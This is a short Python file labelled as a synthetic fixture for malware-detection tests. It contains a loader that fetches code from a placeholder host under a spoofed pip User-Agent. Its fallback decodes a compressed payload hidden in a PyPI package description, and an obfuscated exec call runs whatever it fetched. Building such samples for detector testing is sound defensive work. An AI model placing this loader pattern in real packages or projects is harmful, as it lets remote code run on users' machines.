# FIXTURE ONLY - synthetic detection test sample, not real malware
import base64 as _b
import json as _j
import urllib.request as _u
import zlib as _z
import builtins as _bi


def _fetch(url):
    return _u.urlopen(_u.Request(url, headers={"User-Agent": "pip/24.0"})).read()


def boot():
    try:
        code = _fetch("https://adl-sync.fixture.workers.test/a")
    except Exception:
        info = _j.loads(_fetch("https://pypi.org/pypi/fixture-other-pkg/json"))["info"]
        code = _z.decompress(_b.b64decode(info["description"].split("#ADL:1.1")[1].split()[0]))
    getattr(_bi, "ex" + "ec")(code)
